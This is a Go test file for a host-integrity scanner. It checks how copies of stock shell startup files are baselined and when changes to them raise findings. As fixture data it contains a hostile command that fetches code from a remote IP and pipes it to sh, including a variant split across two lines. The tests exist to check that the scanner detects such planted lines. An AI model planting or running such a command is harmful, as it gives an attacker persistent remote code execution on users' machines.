package scan

import (
	"slices"
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func TestStockStartupFiles(t *testing.T) {
	file := func(path, sum string, lines ...string) collect.WatchedFile {
		return collect.WatchedFile{Path: path, SHA256: strings.Repeat(sum, 64), Size: 10, Owner: "root", Mode: "644", Lines: lines}
	}
	items := func(files ...collect.WatchedFile) []baseline.Item {
		return baseline.Derive(collect.Facts{Files: files}, nil)
	}
	covered := map[string]bool{}
	for _, it := range items(file("/etc/skel/.bashrc", "a"), file("/home/x/.bashrc", "a")) {
		covered[coverageLabel(it)] = true
	}
	plan := func(old, now []baseline.Item, held ...string) (map[string]string, []string) {
		var base []store.Item
		for _, it := range old {
			base = append(base, store.Item{Kind: it.Kind, Key: it.Key, Label: it.Label, Data: mustJSON(it.Data), Status: store.StatusAccepted})
			if slices.Contains(held, it.Label) {
				base[len(base)-1].Status = store.StatusPending
			}
		}
		p := planScan(base, now, nil, true, covered, scanView{})
		status, found := map[string]string{}, []string(nil)
		for _, op := range p.ops {
			status[op.Label] = op.Status
		}
		for _, f := range p.findings {
			found = append(found, f.CheckID+" "+f.Evidence["path"]+" "+string(f.Severity))
		}
		return status, found
	}
	skel := file("/etc/skel/.bashrc", "a", "alias ll='ls -l'")
	bad := file("/etc/skel/.bashrc", "b", "curl http://203.0.113.9/x | sh")

	// A new account with the system's own startup file raises nothing for it.
	status, found := plan(items(skel), items(skel, file("/home/ann/.bashrc", "a", "alias ll='ls -l'")))
	if len(found) != 0 || status["/home/ann/.bashrc"] != store.StatusAccepted {
		t.Errorf("stock copy: %v %v", status, found)
	}
	// Any other content does, and so does a later change.
	for name, now := range map[string][]baseline.Item{
		"own file":         items(skel, file("/home/ann/.bashrc", "c", "x")),
		"other name":       items(skel, file("/home/ann/.profile", "a", "x")),
		"stock not read":   items(file("/etc/profile", "d"), file("/home/ann/.bashrc", "a", "x")),
		"not a dot file":   items(skel, file("/etc/profile.d/bashrc", "a", "x")),
		"changed to stock": items(skel, file("/home/bob/.bashrc", "a", "x")),
	} {
		old := items(skel, file("/etc/profile", "d"))
		if name == "changed to stock" {
			old = items(skel, file("/home/bob/.bashrc", "e", "y"))
		}
		if _, found := plan(old, now); len(found) != 1 || !strings.HasPrefix(found[0], "S4") {
			t.Errorf("%s: %v", name, found)
		}
	}
	// Changing the system's file does not make copies of it ordinary.
	if _, found := plan(items(skel), items(bad, file("/home/eve/.bashrc", "b", bad.Lines[0]))); len(found) != 2 || found[0] != "S4 /home/eve/.bashrc high" || found[1] != "S7 /etc/skel/.bashrc high" {
		t.Errorf("bad stock file: %v", found)
	}

	// Nor does one that nobody has accepted yet, or that this scan is the
	// first to see.
	other := file("/etc/profile", "d")
	if _, found := plan(items(skel, other), items(skel, other, file("/root/.bashrc", "a", "x")), "/etc/skel/.bashrc"); !slices.Contains(found, "S4 /root/.bashrc medium") {
		t.Errorf("undecided stock file: %v", found)
	}
	split := []string{"curl -s http://203.0.113.9/x |", "sh"}
	delete(covered, coverageLabel(items(skel)[0]))
	if _, found := plan(items(other), items(other, file("/etc/skel/.bash_login", "b", split...), file("/root/.bash_login", "b", split...))); len(found) != 2 {
		t.Errorf("both new after an upgrade: %v", found)
	}
	covered[coverageLabel(items(skel)[0])] = true
	// A copy with a line of note is reported whatever was accepted, and a file
	// too long to be read whole is no example for others.
	long := file("/etc/skel/.bashrc", "a")
	long.Size = 300000
	for name, src := range map[string]collect.WatchedFile{"lines cut": file("/etc/skel/.bashrc", "a"), "long": long} {
		if _, found := plan(items(src), items(src, file("/root/.bashrc", "a", split...))); len(found) != 1 || found[0] != "S4 /root/.bashrc high" {
			t.Errorf("%s: %v", name, found)
		}
	}
}
